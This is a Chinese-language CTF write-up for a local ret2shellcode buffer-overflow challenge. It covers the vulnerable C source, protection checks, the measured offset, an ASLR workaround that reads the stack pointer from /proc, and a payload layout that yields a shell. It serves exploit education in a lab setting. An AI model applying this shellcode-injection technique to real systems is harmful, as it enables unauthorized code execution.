# 第 2 题 · ret2shellcode

> 题目来源：[ctf-wiki/ctf-challenges · ret2shellcode-example](https://github.com/ctf-wiki/ctf-challenges/tree/master/pwn/linux/user-mode/stackoverflow/ret2shellcode/ret2shellcode-example)
> 教程：[CTF-Wiki · 基础 ROP · ret2shellcode](https://ctf-wiki.org/pwn/linux/user-mode/stackoverflow/x86/basic-rop/#ret2shellcode)
> 纯本地教学，不连接任何真实目标。

## 1. 题目与源码

| 文件 | 说明 |
|---|---|
| `ret2shellcode.c` | **复刻源码**（题库只给二进制，无 .c；按教程 IDA 片段 + 反汇编核对还原） |
| `ret2shellcode` | 原版 32 位二进制 |
| `exploit_ret2shellcode.py` | 我的脚本：**本机可跑的版本**（栈上执行 shellcode） |
| `exploit_ret2shellcode_classic.py` | 教程原版写法（跳 bss），**在本机会失败**，留作对照 |

题目逻辑：

```c
char buf2[100];              // .bss，0x0804a080

int main(void) {
    char buf1[100];          // 栈上
    puts("No system for you this time !!!");
    gets(buf1);              // ← 溢出点
    strncpy(buf2, buf1, 100);// ← 把输入抄到 bss，给 shellcode 找落点
    printf("bye bye ~");
}
```

## 2. 保护（注意这里最容易误判）

```bash
pwn checksec ./ret2shellcode
```

```
Arch:     i386-32-little
RELRO:    Partial RELRO
Stack:    No canary found
NX:       NX enabled on new kernels
PIE:      No PIE (0x8048000)
Stack:    Executable          ← GNU_STACK 是 RWE，栈可执行
RWX:      Has RWX segments
```

`Stack: Executable` 说的是**栈**，不是 bss。实测运行时的段权限：

```
$ gdb -nx -q -batch -ex 'b main' -ex 'r' -ex 'info proc mappings' ./ret2shellcode
0x08048000 0x08049000  r-xp   ← .text
0x08049000 0x0804a000  r--p
0x0804a000 0x0804b000  rw-p   ← ★ bss（buf2 在这里）不可执行！
0xfffdd000 0xffffe000  rwxp   ← ★ 栈反而是可执行的
```

**所以教程"跳 bss 的 buf2"在本机必然 SIGSEGV。** 这不是脚本写错，是内核/链接器行为变了
（教程原文也提醒过：新内核不再默认给可写可执行段）。

## 3. 原理

ret2shellcode = 自己往内存里放假 shellcode 并让程序跳过去执行。
前提是**目标内存可执行**。本机满足这个前提的地方是**栈**（`rwxp`），
所以思路变为：把 shellcode 放在栈缓冲区里，返回地址指向缓冲区起点。

难点只有一个：**栈地址受 ASLR 随机化**。本脚本的解法：

```python
# 程序阻塞在 read(0,...) 时，读 /proc/<pid>/syscall 拿用户态 SP
with open('/proc/%d/syscall' % p.pid) as f:
    fields = f.read().split()
nr = int(fields[0])       # i386 上 3 = read
sp = int(fields[7], 16)   # 第 8 个字段是 SP
buf = sp + SP_TO_BUF      # 再加固定偏移，得到缓冲区地址
```

`SP_TO_BUF` 实测 **0x16c** 且**多次运行恒定**（见下节），因为
`gets → _IO_getline → read` 这条调用链的栈帧布局是固定的。

## 4. 关键实测数据

### 4.1 偏移 = 112

```bash
ulimit -c unlimited
cd /tmp && cp /mnt/e/ROP/answer/02-ret2shellcode/ret2shellcode .
python3 -c "
from pwn import *
p = process('./ret2shellcode'); p.recvuntil(b'!!!')
p.sendline(cyclic(200)); p.wait()"
gdb -nx -q -batch ./ret2shellcode core -ex 'printf "EIP=%#x\n",$eip'
python3 -c "from pwn import cyclic_find; print(cyclic_find(0x62616164))"   # 112
```

### 4.2 SP_TO_BUF = 0x16c 恒定

连续 3 次：读 `/proc/pid/syscall` 的 SP，崩溃后从 core 读 ESP，`buf = ESP - 0x74`：

```
run0: SP_at_read=0xffc789b0  buf=0xffc78b1c  K=-0x16c
run1: SP_at_read=0xff91eaa0  buf=0xff91ec0c  K=-0x16c
run2: SP_at_read=0xfffe88c0  buf=0xfffe8a2c  K=-0x16c
```

即 `buf = SP + 0x16c`，与 ASLR 无关。

> 如果哪天 glibc 大版本更新导致这个偏移变了，按上面同样方法重测一次即可。
> 备选方案：`process(BIN, aslr=False)` 关掉 ASLR，把地址直接写死。

### 4.3 教程原版为什么失败

```bash
python3 exploit_ret2shellcode_classic.py
# 输出只剩 "bye bye ~"，进程被 SIGSEGV 杀掉
# → 跳到了 0x804a080，但那一页是 rw-p，取指越权
```

## 5. 脚本与运行

```bash
cd answer/02-ret2shellcode
python3 exploit_ret2shellcode.py
```

实测输出：

```
[+] shellcode 44 字节
[+] SP = 0xff823460  →  buf = 0xff8235cc
[*] payload 长度 = 116
$ id
uid=1000(roya) ...
```

payload 结构：

```
┌──────────────┬──────────────────┬──────────────┐
│ shellcode 44B│ 'A' × 68         │ p32(buf)     │
└──────────────┴──────────────────┴──────────────┘
   buf 起点        补到 112            返回地址→栈
```

## 6. 坑

1. **别被 `RWX: Has RWX segments` 骗了**，那是 `GNU_STACK RWE`（栈），bss 实测是 `rw-p`。
2. shellcode 里不能有 `\n`（`gets` 遇换行停止），也不能有 `\x00`（`strncpy` 会提前截断）。
   `shellcraft.sh()` 生成的 44 字节两者都没有，脚本里有断言检查。
3. `/proc/<pid>/syscall` 在 i386 上系统调用号 `3` 就是 `read`（不是 `close`，`close` 是 6）。
4. 自动化发送后续命令时要**等一下**：靶机 stdin 是行缓冲，`gets` 会把已到达的数据
   一次性读进 stdio 缓冲，发太早会被吞掉。

## 7. 32 位 / 64 位差异

| | 32 位（本题） | 64 位 |
|---|---|---|
| shellcode | `shellcraft.sh()` → int 0x80 | `shellcraft.sh()` → syscall 指令 |
| 栈地址 | 32 位，`/proc` 泄漏即可 | 地址带 `\x00` 高位，通常需要真正的信息泄漏 |
| NX | 老二进制常见 `GNU_STACK RWE` | 现代默认 NX，基本要用 `mprotect` 改权限 |
| 偏移 | 112 | 视缓冲区，`p64` 占 8 字节 |
